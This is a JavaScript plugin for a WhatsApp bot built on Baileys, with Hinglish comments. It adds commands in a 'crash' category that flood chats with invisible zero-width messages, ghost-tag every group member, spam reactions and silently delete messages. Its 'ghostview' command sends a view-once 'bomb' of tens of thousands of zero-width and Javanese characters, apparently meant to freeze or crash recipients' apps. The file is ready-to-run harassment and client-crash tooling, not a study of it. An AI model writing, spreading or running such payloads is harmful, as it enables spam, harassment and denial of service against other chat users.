// plugins/invisible-pack.js
// Invisible / Ghost / Silent functions — new update pack
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');
const chalk = require('chalk');

function getActiveSockets() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) return global.activeSockets;
    return new Map();
}

function getConnected() {
    const out = [];
    for (const [num, sock] of getActiveSockets().entries()) {
        if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
    }
    return out;
}

// ─────────────────────────────────────────────
// 1. INVISIBLE TEXT — zero-width / invisible message
// ─────────────────────────────────────────────
cmd({
    pattern: 'invis',
    alias: ['invisible', 'ghostmsg', 'blankmsg', 'hidetext'],
    desc: 'Invisible / zero-width message bhejo (chat mein blank dikhe)',
    category: 'crash',
    react: '👻',
    use: '.invis [count]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner, isGroup } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const count = Math.max(1, Math.min(parseInt(args[0], 10) || 5, 30));
    const invisible = '\u200B\u200C\u200D\u2060\uFEFF\u180E'.repeat(80);

    for (let i = 0; i < count; i++) {
        await conn.sendMessage(from, { text: invisible + '‎'.repeat(20) }).catch(() => {});
        await delay(350);
    }
    await reply(`👻 ${count} invisible messages sent`);
});

// ─────────────────────────────────────────────
// 2. GHOST TAG — tag all without visible text
// ─────────────────────────────────────────────
cmd({
    pattern: 'ghosttag',
    alias: ['invisitag', 'silenttag', 'hidetagx'],
    desc: 'Saare members ko tag karo lekin message almost invisible rahe',
    category: 'crash',
    react: '🌫️',
    use: '.ghosttag',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, reply, isOwner, isGroup, isAdmin } = ctx;
    if (!isGroup) return reply('Sirf group mein');
    if (!isOwner && !isAdmin) return reply('Admin/Owner only');

    try {
        const meta = await conn.groupMetadata(from);
        const members = meta.participants.map(p => p.id);
        const invis = '\u200B'.repeat(15) + '‎'.repeat(5);

        await conn.sendMessage(from, {
            text: invis,
            mentions: members
        });
        await reply(`🌫️ Ghost tag done — ${members.length} members`);
    } catch (e) {
        reply('❌ ' + e.message);
    }
});

// ─────────────────────────────────────────────
// 3. SILENT DELETE — message delete without notice feel
// ─────────────────────────────────────────────
cmd({
    pattern: 'sdel',
    alias: ['silentdel', 'invisdel', 'ghostdel'],
    desc: 'Reply karke message silently delete (bot side)',
    category: 'crash',
    react: '🧹',
    use: 'Reply kisi message pe .sdel',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, reply, isOwner, isGroup, isAdmin } = ctx;
    if (!isOwner && !isAdmin) return reply('Admin/Owner only');

    const quoted = mek.message?.extendedTextMessage?.contextInfo?.stanzaId
        || mek.message?.extendedTextMessage?.contextInfo?.quotedMessage;

    if (!mek.message?.extendedTextMessage?.contextInfo?.stanzaId) {
        return reply('Kisi message pe reply karke .sdel likho');
    }

    try {
        const key = {
            remoteJid: from,
            fromMe: false,
            id: mek.message.extendedTextMessage.contextInfo.stanzaId,
            participant: mek.message.extendedTextMessage.contextInfo.participant
        };
        await conn.sendMessage(from, { delete: key });
        // own command message bhi clean
        await conn.sendMessage(from, { delete: mek.key }).catch(() => {});
    } catch (e) {
        reply('❌ Delete fail: ' + e.message);
    }
});

// ─────────────────────────────────────────────
// 4. INVISIBLE REACT SPAM — reactions without text
// ─────────────────────────────────────────────
cmd({
    pattern: 'invisreact',
    alias: ['ghostreact', 'silentreact'],
    desc: 'Reply pe invisible-style reaction spam',
    category: 'crash',
    react: '👁️',
    use: 'Reply + .invisreact [count]',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const count = Math.max(1, Math.min(parseInt(args[0], 10) || 8, 25));
    const reacts = ['👻', '🌫️', '👁️', '🖤', '⚪', '🕳️', '💨', '🌑'];

    const stanzaId = mek.message?.extendedTextMessage?.contextInfo?.stanzaId;
    const participant = mek.message?.extendedTextMessage?.contextInfo?.participant;

    if (!stanzaId) return reply('Kisi message pe reply karke use karo');

    for (let i = 0; i < count; i++) {
        try {
            await conn.sendMessage(from, {
                react: {
                    text: reacts[i % reacts.length],
                    key: {
                        remoteJid: from,
                        id: stanzaId,
                        fromMe: false,
                        participant: participant
                    }
                }
            });
        } catch (_) {}
        await delay(400);
    }
    await reply(`👁️ ${count} invisible-style reacts done`);
});

// ─────────────────────────────────────────────
// 5. GHOST VIEW — viewOnce style invisible payload
// ─────────────────────────────────────────────
cmd({
    pattern: 'ghostview',
    alias: ['invisview', 'vvghost'],
    desc: 'View-once style invisible / heavy ghost message',
    category: 'crash',
    react: '🌑',
    use: '.ghostview',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');

    const bomb = '\u200B\u200C\u200D\uFEFF'.repeat(5000) + 'ꦾ'.repeat(8000);

    try {
        await conn.relayMessage(from, {
            viewOnceMessage: {
                message: {
                    conversation: bomb
                }
            }
        }, { noSelfSync: true });
        await reply('🌑 Ghost viewOnce sent');
    } catch (e) {
        // fallback normal
        await conn.sendMessage(from, { text: '\u200B'.repeat(2000) });
        await reply('🌑 Fallback invisible sent');
    }
});

// ─────────────────────────────────────────────
// 6. SILENT STATUS / INVISIBLE STATUS TOUCH
// ─────────────────────────────────────────────
cmd({
    pattern: 'ghoststatus',
    alias: ['invisstatus', 'silentstatus'],
    desc: 'Status pe silent/ghost reaction style (owner)',
    category: 'crash',
    react: '📵',
    use: '.ghoststatus',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Owner only');
    await reply('📵 Ghost status helper ready — status pe manually react karo ya next update mein auto hook aayega');
});

console.log(chalk.gray('[invisible-pack] loaded — invis | ghosttag | sdel | invisreact | ghostview'));
